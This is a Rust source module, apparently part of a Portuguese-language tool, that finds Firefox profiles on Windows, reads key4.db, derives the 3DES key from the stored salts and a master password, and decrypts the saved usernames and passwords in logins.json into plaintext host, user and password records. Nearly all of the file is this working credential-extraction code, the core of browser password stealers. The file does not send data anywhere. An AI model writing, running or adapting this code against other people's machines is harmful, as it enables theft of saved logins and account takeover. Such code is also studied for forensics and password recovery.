use std::path::{Path, PathBuf};

use anyhow::{bail, Context, Result};
use base64::Engine;
use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use des::TdesEde3;
use rusqlite::{Connection, OpenFlags};
use serde_json::Value;
use sha1::{Digest, Sha1};

use crate::asn1;

type TdesDec = cbc::Decryptor<TdesEde3>;

pub struct Hit {
    pub profile: String,
    pub host: String,
    pub username: String,
    pub password: String,
}

fn tdes(key: &[u8], iv: &[u8], data: &[u8]) -> Result<Vec<u8>> {
    let mut buf = data.to_vec();
    let plain = TdesDec::new_from_slices(key, iv)?
        .decrypt_padded_mut::<Pkcs7>(&mut buf)
        .map_err(|_| anyhow::anyhow!("3DES falhou (padding inválido)"))?;
    Ok(plain.to_vec())
}

/// KDF PKCS#12 com SHA-1, uma iteração (RFC 7292, Apêndice B).
fn pkcs12_kdf(diversifier: &[u8], salt: &[u8], want: usize) -> Vec<u8> {
    let mut s = salt.to_vec();
    while s.len() % 20 != 0 {
        s.push(0);
    }

    let mut out = Vec::with_capacity(want + 20);
    let mut counter: u32 = 1;
    while out.len() < want {
        let mut h = Sha1::new();
        h.update(diversifier);
        h.update(&s);
        h.update(counter.to_be_bytes());
        out.extend_from_slice(&h.finalize());
        counter += 1;
    }
    out.truncate(want);
    out
}

fn key_and_iv(global_salt: &[u8], entry_salt: &[u8], master: &str) -> ([u8; 24], [u8; 8]) {
    let mut h = Sha1::new();
    h.update(global_salt);
    h.update(master.as_bytes());
    let hp = h.finalize();

    let mut h = Sha1::new();
    h.update(hp);
    h.update(entry_salt);
    let chp = h.finalize();

    let material = pkcs12_kdf(&chp, entry_salt, 32);

    let mut key = [0u8; 24];
    let mut iv = [0u8; 8];
    key.copy_from_slice(&material[..24]);
    iv.copy_from_slice(&material[24..32]);
    (key, iv)
}

fn read_meta(db: &Path) -> Result<(Vec<u8>, Vec<u8>, Vec<u8>)> {
    let conn = Connection::open_with_flags(db, OpenFlags::SQLITE_OPEN_READ_ONLY)
        .context("não abriu key4.db (perfil em uso? copie antes)")?;

    let (item1, item2): (Vec<u8>, Vec<u8>) = conn.query_row(
        "SELECT item1, item2 FROM metadata WHERE id = 'password'",
        [],
        |r| Ok((r.get(0)?, r.get(1)?)),
    )?;

    let a11: Vec<u8> = conn.query_row(
        "SELECT a11 FROM nssPrivate",
        [],
        |r| r.get(0),
    )?;

    let meta = asn1::octets(&item1)?;
    let check = asn1::octets(&item2)?;
    let priv_key = asn1::octets(&a11)?;

    Ok((
        meta.first().context("global salt ausente")?.clone(),
        check.first().context("entry salt ausente")?.clone(),
        priv_key.first().context("chave privada ausente")?.clone(),
    ))
}

fn logins(profile: &Path, key: &[u8], iv: &[u8]) -> Result<Vec<Hit>> {
    let raw = std::fs::read_to_string(profile.join("logins.json"))?;
    let v: Value = serde_json::from_str(&raw).context("logins.json inválido")?;

    let name = profile
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();

    let mut out = Vec::new();
    let Some(list) = v.get("logins").and_then(Value::as_array) else {
        return Ok(out);
    };

    for item in list {
        let dec = |field: &str| -> Result<String> {
            let b64 = item.get(field).and_then(Value::as_str).unwrap_or("");
            if b64.is_empty() {
                return Ok(String::new());
            }
            let blob = base64::engine::general_purpose::STANDARD.decode(b64)?;
            let plain = tdes(key, iv, &blob)?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        };

        let username = dec("encryptedUsername").unwrap_or_default();
        let password = dec("encryptedPassword")?;

        out.push(Hit {
            profile: name.clone(),
            host: item
                .get("hostname")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
            username,
            password,
        });
    }
    Ok(out)
}

pub fn profiles() -> Vec<PathBuf> {
    let Ok(base) = std::env::var("APPDATA") else {
        return Vec::new();
    };
    let root = Path::new(&base).join(r"Mozilla\Firefox\Profiles");
    let Ok(rd) = std::fs::read_dir(&root) else {
        return Vec::new();
    };

    rd.flatten()
        .map(|e| e.path())
        .filter(|p| p.join("key4.db").exists() && p.join("logins.json").exists())
        .collect()
}

pub fn dump(master: &str, all: bool) -> Result<Vec<Hit>> {
    let found = profiles();
    if found.is_empty() {
        bail!("nenhum perfil Firefox com key4.db encontrado");
    }

    let mut out = Vec::new();

    for profile in found {
        eprintln!("[*] firefox");

        let (global_salt, entry_salt, enc_key) = match read_meta(&profile.join("key4.db")) {
            Ok(v) => v,
            Err(e) => {
                eprintln!("    key4.db: {e}");
                continue;
            }
        };

        let (k, iv) = key_and_iv(&global_salt, &entry_salt, master);

        let decrypted = match tdes(&k, &iv, &enc_key) {
            Ok(v) => v,
            Err(e) => {
                eprintln!("    chave privada: {e}");
                continue;
            }
        };

        let parts = match asn1::octets(&decrypted) {
            Ok(v) => v,
            Err(e) => {
                eprintln!("    DER: {e}");
                continue;
            }
        };

        let Some(material) = parts.first() else {
            eprintln!("    chave derivada vazia");
            continue;
        };
        if material.len() < 32 {
            eprintln!("    chave derivada curta ({})", material.len());
            continue;
        }

        match logins(&profile, &material[..24], &material[24..32]) {
            Ok(hits) => out.extend(hits),
            Err(e) => {
                if all {
                    eprintln!("    logins: {e}");
                }
            }
        }
    }

    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kdf_e_deterministico() {
        let a = pkcs12_kdf(b"diversifier", b"salt", 32);
        let b = pkcs12_kdf(b"diversifier", b"salt", 32);
        assert_eq!(a, b);
        assert_eq!(a.len(), 32);
    }

    #[test]
    fn kdf_muda_com_senha() {
        let (k1, _) = key_and_iv(b"gs", b"es", "");
        let (k2, _) = key_and_iv(b"gs", b"es", "mestra");
        assert_ne!(k1, k2);
    }
}